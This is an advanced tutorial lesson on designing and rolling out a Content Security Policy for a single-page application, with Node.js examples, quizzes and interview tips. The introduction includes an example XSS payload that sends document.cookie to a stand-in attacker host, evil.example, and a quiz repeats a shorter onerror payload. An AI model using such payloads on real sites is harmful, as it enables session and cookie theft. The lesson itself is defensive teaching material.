---
summary: A Content Security Policy (CSP) tells the browser which scripts, styles, connections and frames a page may use, so an injected script cannot run. You will design a real policy for a single-page application step by step, choose between nonces, hashes and allowlists, and roll it out without breaking production.
difficulty: advanced
minutes: 45
objectives:
  - Explain what threat a CSP defends against and why it is a second layer behind output encoding
  - Design a strict script-src for a SPA using nonces or hashes and 'strict-dynamic'
  - Choose the remaining directives (connect-src, img-src, frame-ancestors, base-uri, object-src) from what the app really loads
  - Roll out a policy safely with Content-Security-Policy-Report-Only and violation reports
  - Compare nonce-based, hash-based and allowlist-based policies and say when each fits
---

## Introduction

Imagine an attacker finds a place in your single-page application (SPA) where a user's comment
is inserted into the page as HTML. They post a comment containing
`<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`. Every visitor who
opens that comment runs the attacker's code with the full power of your origin. This is
**Cross-Site Scripting (XSS)**, covered in [[b3-interview-xss-csrf]] and [[b3-xss]].

The first fix is always to stop the injection: encode output, avoid `innerHTML`, sanitise any
HTML you must render. But large apps have thousands of rendering paths, third-party libraries
and old code. A **Content Security Policy (CSP)** is a second line of defence: an HTTP response
header that tells the browser which sources of script, style, images, connections and frames
this page is allowed to use. If the attacker's markup gets in anyway, the browser refuses to run
it.

"Design a CSP for our SPA" is a common senior interview question because a good answer shows
you know how scripts reach a page, why the obvious policy is weak, and how to ship a security
header to millions of users without an outage. This lesson builds that answer. The directive
reference lives in [[b3-csp]] and [[b3-csp-directives]]; here we focus on design decisions.

## Before you start

- [[b3-same-origin]] — what an origin is, because most CSP sources are origins.
- [[b3-xss]] — the attack CSP mitigates; you need to know how injected markup turns into running code.
- [[b3-critical-rendering-path]] — how the HTML document loads scripts and styles, since CSP
  checks each of those loads.

## The intuition

Think of the browser as a security guard at the door of your page and the CSP as the guest list
you hand it with the HTML. Every time something tries to come in — a `<script>`, an inline
`onclick`, a `fetch()` to some host, an `<iframe>` — the guard checks the list. Things not on
the list are turned away and logged.

The design question is how you write the list. A list of *places* ("anyone from
`cdn.example.com`") is easy to write but weak, because attackers can often find something
useful at an allowed place. A list of *tickets* ("anyone holding today's secret number") is
stronger, because only scripts your server deliberately marked can enter. Modern CSP design is
mostly about moving from places to tickets for scripts. The analogy stops at one point: the
guard never stops code that is already inside and running legitimately, so a CSP does not fix
bugs in your own trusted scripts.

## How a policy is delivered and enforced

The server sends the policy as a response header on the HTML document:

```http title="Response header"
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
```

A policy is a list of **directives** separated by semicolons. Each directive names a kind of
resource (`script-src`, `img-src`, `connect-src`) and lists allowed **source expressions**:
`'self'` (the page's own origin), a host such as `https://cdn.example.com`, a scheme such as
`data:`, a nonce, a hash, or keywords such as `'none'`. **`default-src`** is the fallback for
fetch directives you do not list.

The browser applies the policy to everything that document does. A blocked script is not
fetched or not executed, an error appears in the console, and if you configured reporting a
JSON violation report is sent. Two facts matter for SPAs:

- Only the policy on the **document** response matters for the page. Headers on your JavaScript
  bundles or API responses do not change what the page may load.
- A policy can also be given in `<meta http-equiv="Content-Security-Policy">`, but then
  `frame-ancestors`, `report-uri`/`report-to` and `sandbox` are ignored, and it only applies to
  content after the tag. Prefer the header.

If several policies are sent, the browser enforces **all** of them: a resource must pass every
policy. Adding a second policy can only make things stricter.

## Step 1: inventory what the SPA really loads

You cannot design a policy from the directive list. You design it from the app. Before writing
anything, list:

1. Where the HTML shell comes from (a CDN serving static `index.html`, or a server rendering it).
2. Every script: your bundles, any inline bootstrapping script, analytics, tag managers, chat
   widgets, payment SDKs, and the scripts *those* scripts load.
3. Every network destination your code calls with `fetch`, XHR, WebSocket or `EventSource`.
4. Images, fonts and media hosts (CDN, user avatars, `data:` or `blob:` URLs).
5. Styles: stylesheets, inline `<style>` tags, `style="..."` attributes, CSS-in-JS libraries.
6. Frames you embed (YouTube, payment iframes) and who is allowed to embed *you*.

The DevTools Network panel ([[b3-devtools-network]]) filtered by type gives most of this, and a
report-only policy (Step 5) catches the rest. For our running example, the SPA is served from
`https://app.example.com`, its bundles come from `https://cdn.example.com`, it calls
`https://api.example.com`, shows images from the CDN plus `data:` placeholders, and has one
inline script that sets runtime config.

## Step 2: the script policy — the part that matters

XSS is about scripts, so `script-src` decides whether your CSP has any real security value.

### Why the allowlist policy is weak

The first draft most people write is:

```http title="A weak policy"
Content-Security-Policy: script-src 'self' https://cdn.example.com https://www.google-analytics.com 'unsafe-inline'
```

Two problems. First, **`'unsafe-inline'`** allows every inline `<script>` and every event
handler attribute such as `onerror=`. The attacker's payload from the introduction is an inline
handler, so this policy blocks nothing. Second, even without `'unsafe-inline'`, a **host
allowlist** trusts every file on that host. Large shared hosts often contain JSONP endpoints
(URLs that wrap any callback name you pass into executable JavaScript) or old library versions
that turn harmless HTML attributes into code. Google's research on real policies (the 2016 "CSP
Is Dead, Long Live CSP!" paper) found that the large majority of allowlist policies could be
bypassed this way. An allowlist also needs constant upkeep as vendors change domains.

### Nonces: a ticket on each script

A **nonce** ("number used once") is a random value the server generates for every response. It
appears in the header and on each script tag the server intends to run:

```http title="Header"
Content-Security-Policy: script-src 'nonce-4AEemGb0xJptoIGFP3Nd' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

```html title="index.html (as rendered for this one response)"
<script nonce="4AEemGb0xJptoIGFP3Nd">
  window.__CONFIG__ = { apiBase: 'https://api.example.com' };
</script>
<script nonce="4AEemGb0xJptoIGFP3Nd" src="https://cdn.example.com/app.3f9a.js"></script>
```

The browser runs a script only if its `nonce` attribute matches. An attacker injecting markup
cannot know the nonce because it changes on every response, so their `<script>` is blocked.
Inline event handlers like `onerror=` cannot carry a nonce at all, so they are always blocked
under this policy. When a nonce or hash is present, CSP Level 2+ browsers also ignore any
`'unsafe-inline'` in the same directive — which is why some policies keep `'unsafe-inline'` as a
fallback for very old browsers without weakening modern ones.

The nonce must be **unpredictable and fresh per response**: at least 128 bits from a
cryptographic random source, never a constant, never cached in a shared HTML file.

### 'strict-dynamic': trust propagates to loaded scripts

An SPA's bundle loads more code at runtime: lazy route chunks, a tag manager that injects
analytics. Those scripts are created by your code with `document.createElement('script')` and
carry no nonce. **`'strict-dynamic'`** says: a script that was allowed by nonce or hash may load
further scripts, and they are trusted too. Trust flows from your trusted code, not from a host.

With `'strict-dynamic'` present, browsers that support it (all current major browsers) ignore
host sources and `'self'` in `script-src`, and they still block parser-inserted scripts that
lack a nonce — so an injected `<script src>` stays blocked while your
`createElement('script')` calls work. One catch: `document.write('<script ...>')` counts as
parser-inserted, so old widgets that use it break.

### Hashes: tickets for static HTML

If your `index.html` is a static file on a CDN, there is no server to mint a nonce per response.
Use a **hash** instead: the SHA-256 (or SHA-384/512) of the exact inline script text, computed at
build time.

```js title="hash-inline.js"
const { createHash } = require('node:crypto');

// The exact text between <script> and </script>, byte for byte.
const inline = "window.__CONFIG__ = { apiBase: 'https://api.example.com' };";
const digest = createHash('sha256').update(inline, 'utf8').digest('base64');
console.log(`'sha256-${digest}'`);

// One extra space changes the hash completely.
const edited = inline + ' ';
console.log(createHash('sha256').update(edited, 'utf8').digest('base64') === digest);
```

```output
'sha256-AC+kDMM/dKKIgUSZm9imrMqFOSGMfMy4gPPn8qWiwDk='
false
```

The first line is the source expression you put into `script-src`. The second shows why
hash policies are fragile: whitespace or a minifier change produces a new hash, so hash
generation must be part of the build, not a manual step. For external bundles, a static SPA can
use `script-src 'self'` (or the CDN host) plus a hash for the one inline loader, then add
`'strict-dynamic'` so the loader can fetch everything else. The cleanest option is to have no
inline scripts at all — move runtime config into a JSON file fetched at start, or a
`<script type="application/json">` data block that is read with `JSON.parse` (data blocks are
not executed, so CSP does not block them).

### Trusted Types: closing DOM XSS sinks

Nonces stop injected *markup* from running. They do not stop your own trusted code from being
tricked: with `'strict-dynamic'`, if your code does `script.src = urlFromQueryString`, the
browser trusts that script because trusted code created it. The directive
`require-trusted-types-for 'script'` makes the browser reject strings passed to dangerous DOM
sinks (`innerHTML`, `eval`, `script.src`) unless they come from an approved policy object. It is
supported in Chromium-based browsers; check current support for others before relying on it.
Treat it as an optional third layer, rolled out in report-only mode first because many libraries
need changes. [[b3-xss-dom-based]] covers the sinks.

## Step 3: the rest of the policy

Once scripts are locked down, the other directives limit damage and close side doors. Build
them from the Step 1 inventory.

| Directive | Value for the example | Why |
|---|---|---|
| `default-src` | `'self'` | Fallback; anything not listed is same-origin only |
| `connect-src` | `'self' https://api.example.com` | Limits where `fetch`, XHR, WebSocket can send data, making exfiltration harder |
| `img-src` | `'self' data: https://cdn.example.com` | Images are also an exfiltration channel (`new Image().src = ...`) |
| `style-src` | `'self'` (plus nonce if needed) | Injected CSS can leak data via attribute selectors |
| `font-src` | `'self'` | Fonts from your origin only |
| `object-src` | `'none'` | Plugins (`<object>`, `<embed>`) are an old script-execution route |
| `base-uri` | `'none'` | Stops an injected `<base href>` from redirecting relative script URLs |
| `frame-ancestors` | `'none'` | Who may embed you; prevents clickjacking. Header only |
| `form-action` | `'self'` | Stops injected forms posting credentials elsewhere |

`connect-src` deserves care in SPAs because it is where the app breaks first: every API host,
analytics endpoint, error tracker, WebSocket URL (`wss://`) and dev server must be listed.
`frame-ancestors` replaces the older `X-Frame-Options` header and is covered in
[[b3-csp-frame-ancestors]].

**Styles** are the usual sticking point. CSS-in-JS libraries inject `<style>` tags at runtime;
many accept a nonce option. `style="..."` attributes written in HTML need `'unsafe-inline'` for
`style-src` (or `'unsafe-hashes'` with hashes). Setting `element.style.color` from JavaScript is
not blocked by CSP. Many teams accept `'unsafe-inline'` for styles as a deliberate trade-off,
since injected CSS is far less dangerous than injected script.

## Worked example: generating the header per request

Here is the full policy for the example SPA, generated on the server that renders `index.html`.

```js title="csp.js"
const { randomBytes } = require('node:crypto');

function buildCsp(nonce) {
  const policy = {
    'default-src': ["'self'"],
    'script-src': [`'nonce-${nonce}'`, "'strict-dynamic'"],
    'style-src': ["'self'"],
    'img-src': ["'self'", 'data:', 'https://cdn.example.com'],
    'connect-src': ["'self'", 'https://api.example.com'],
    'font-src': ["'self'"],
    'object-src': ["'none'"],
    'base-uri': ["'none'"],
    'frame-ancestors': ["'none'"],
    'form-action': ["'self'"],
  };
  return Object.entries(policy)
    .map(([directive, sources]) => `${directive} ${sources.join(' ')}`)
    .join('; ');
}

// A fresh, unguessable nonce for every response.
const nonce = randomBytes(16).toString('base64');
console.log(nonce.length);
console.log(buildCsp('rAnd0m123').split('; ').join(';\n'));
```

```output
24
default-src 'self';
script-src 'nonce-rAnd0m123' 'strict-dynamic';
style-src 'self';
img-src 'self' data: https://cdn.example.com;
connect-src 'self' https://api.example.com;
font-src 'self';
object-src 'none';
base-uri 'none';
frame-ancestors 'none';
form-action 'self'
```

`randomBytes(16)` gives 128 random bits; base64 encodes them as 24 characters. The fixed
`'rAnd0m123'` is only there so the printed output is stable — in a real handler you pass the
fresh nonce into both `buildCsp` and the HTML template, then send
`Content-Security-Policy: <result>`. Keeping the policy as an object makes code review easy:
adding a host is a one-line diff someone can question.

Two production details follow from the nonce rule. The rendered HTML must not be cached by a
shared CDN with its nonce baked in (or the nonce stops being secret and reused), so either
render per request or have the edge inject a fresh nonce. And the HTML must be the only place
the nonce appears; never echo it into a URL or a JSON API.

## Step 4: the request flow, end to end

```mermaid title="How a nonce policy blocks an injected script"
sequenceDiagram
  participant B as Browser
  participant S as App server
  participant C as CDN
  B->>S: GET /
  S-->>B: HTML + CSP header (nonce N)
  B->>C: GET app.js (tag has nonce N)
  C-->>B: app.js runs
  Note over B: app.js creates a lazy chunk script
  B->>C: GET route.js (allowed by strict-dynamic)
  Note over B: Injected img onerror handler found
  B--xB: Blocked, no nonce; report sent
```

The browser trusts `app.js` because its tag carries this response's nonce, trusts `route.js`
because trusted code created it, and blocks the injected handler because nothing vouches for it.

## Step 5: rolling it out safely

A CSP that breaks checkout is worse than no CSP for a day, so ship it in two phases.

**Phase 1 — report only.** Send the policy as
`Content-Security-Policy-Report-Only`. The browser evaluates it and reports violations but
blocks nothing. Configure reporting with the `Reporting-Endpoints` header and the `report-to`
directive; keep the older `report-uri` directive too, because some browsers still only support
it. Collect reports for one or two release cycles, fix legitimate violations (a forgotten
analytics host, an inline handler in an old template), and ignore noise: browser extensions
inject scripts and generate reports you cannot fix. [[b3-csp-report-only]] covers report format.

**Phase 2 — enforce.** Switch the header name to `Content-Security-Policy`, keep reporting on,
and alert on sudden spikes, which usually mean a deployment added a new dependency — or an
attack attempt. You can run an enforced policy and a stricter report-only policy at the same
time to test the next tightening step. [[b3-csp-deployment]] goes deeper.

## Trade-offs and alternatives

| Approach | Strength | Cost | Fits |
|---|---|---|---|
| Nonce + `'strict-dynamic'` | Strong; resists host bypasses | Needs per-response HTML rendering | Server-rendered or edge-rendered SPAs |
| Hash + `'strict-dynamic'` | Strong; works with static HTML | Build step must hash every inline script | Static SPAs on a CDN |
| Host allowlist | Easy to read | Often bypassable; constant maintenance | Non-script directives (`connect-src`, `img-src`) |
| `'unsafe-inline'` in `script-src` | None against XSS | — | Never, except as an old-browser fallback beside a nonce |

CSP does not replace output encoding, sanitisation or framework escaping; it limits what a
missed bug can do. It also does nothing about CSRF ([[b3-interview-xss-csrf]]) or about a
compromised file on an allowed host — use Subresource Integrity (`integrity=` attributes) for
third-party files you load by URL.

## Common mistakes

- **Shipping `'unsafe-inline'` or `'unsafe-eval'` in `script-src` "temporarily".** The policy
  then blocks almost no real XSS. Remove inline handlers and `eval`-style code (`new Function`,
  string `setTimeout`) instead.
- **A static nonce.** A nonce hard-coded in a template or cached in CDN HTML is just a password
  printed on the page. Generate it per response.
- **Forgetting `object-src` and `base-uri`.** `default-src` does not cover `base-uri`, and
  missing `object-src 'none'` leaves plugin routes open on older browsers.
- **Putting `frame-ancestors` in a `<meta>` tag.** It is ignored there; send it as a header.
- **Enforcing on day one.** Start with report-only, or you discover your missing hosts from
  customer complaints.
- **Setting CSP on API responses and thinking the SPA is protected.** The document's policy is
  what governs the page.

## Interview perspective

A strong answer walks through the steps above in order: threat (XSS), inventory, strict
`script-src`, supporting directives, rollout. Interviewers listen for three signals: you reject
`'unsafe-inline'` for scripts and explain why; you know allowlists are bypassable and reach for
nonces or hashes with `'strict-dynamic'`; and you have a rollout plan with report-only mode.

Likely follow-ups:

- *"Our HTML is on a CDN. How do you use nonces?"* — You cannot without per-request rendering;
  use build-time hashes, or have an edge function inject a fresh nonce.
- *"A third-party tag manager loads arbitrary scripts. Now what?"* — With `'strict-dynamic'` it
  works, but anything it loads is fully trusted; CSP cannot sandbox it. Isolate risky third
  parties in a cross-origin iframe ([[b3-iframe-sandbox]]) if that matters.
- *"Does CSP stop data theft if XSS happens?"* — It reduces it: `connect-src`, `img-src` and
  `form-action` limit destinations, but determined attackers can still leak data through allowed
  hosts or navigation. Defence in depth, not a guarantee.

```quiz
Q: Why does a policy of `script-src 'self' 'unsafe-inline'` fail to stop the payload `<img src=x onerror="steal()">`?
- [ ] Because images are governed by `img-src`, not `script-src`
- [x] Because `'unsafe-inline'` allows inline event handler attributes such as `onerror`
- [ ] Because `'self'` matches every script on the page
- [ ] Because CSP only checks external scripts
> `onerror="..."` is inline script, and `'unsafe-inline'` permits it. The image load itself is
> governed by `img-src`, but the dangerous part is the handler, which `script-src` controls.
```

```quiz
Q: What does `'strict-dynamic'` change in a nonce-based policy?
- [ ] It makes the browser generate the nonce automatically
- [ ] It allows all inline event handlers
- [x] Scripts trusted by nonce or hash may load further scripts, and host allowlists are ignored
- [ ] It blocks every script created with `document.createElement`
> Trust propagates from already-trusted code to the scripts it creates, which is what lazy-loaded
> SPA chunks need. Hosts and `'self'` are ignored so allowlist bypasses no longer apply.
```

## Practice

1. Take an app you know and write its Step 1 inventory. Which hosts belong in `connect-src`?
2. Write a report-only policy for a static SPA with one inline config script, using a hash.
3. Explain to a teammate why `'unsafe-inline'` next to a nonce does not weaken modern browsers.
4. A violation report shows `blocked-uri: chrome-extension`. What do you do with it?

## Quick revision {#quick-revision}

- CSP = response header listing allowed sources per resource type; second layer against XSS.
- Only the document's policy governs the page; multiple policies are all enforced.
- `script-src` is the core: use `'nonce-...'` (per response, 128+ random bits) or `'sha256-...'`
  hashes, plus `'strict-dynamic'` for runtime-loaded chunks.
- Never `'unsafe-inline'`/`'unsafe-eval'` for scripts; host allowlists are often bypassable.
- Always add `object-src 'none'`, `base-uri 'none'`, `frame-ancestors` (header only).
- `connect-src`, `img-src`, `form-action` limit exfiltration paths.
- Styles: nonce CSS-in-JS where possible; `'unsafe-inline'` for styles is a common accepted trade-off.
- Roll out with `Content-Security-Policy-Report-Only` + `report-to`/`report-uri`, then enforce.
- Trusted Types (`require-trusted-types-for 'script'`) guards DOM sinks; Chromium-based support.

## Key takeaways {#key-takeaways}

- A CSP limits what injected content can do; it backs up, never replaces, proper escaping.
- The security value of a CSP is almost entirely in `script-src`; design that first.
- Nonces or hashes with `'strict-dynamic'` beat host allowlists for SPAs.
- Static hosting pushes you toward hashes; server or edge rendering allows nonces.
- Design from an inventory of what the app loads, and ship in report-only mode first.
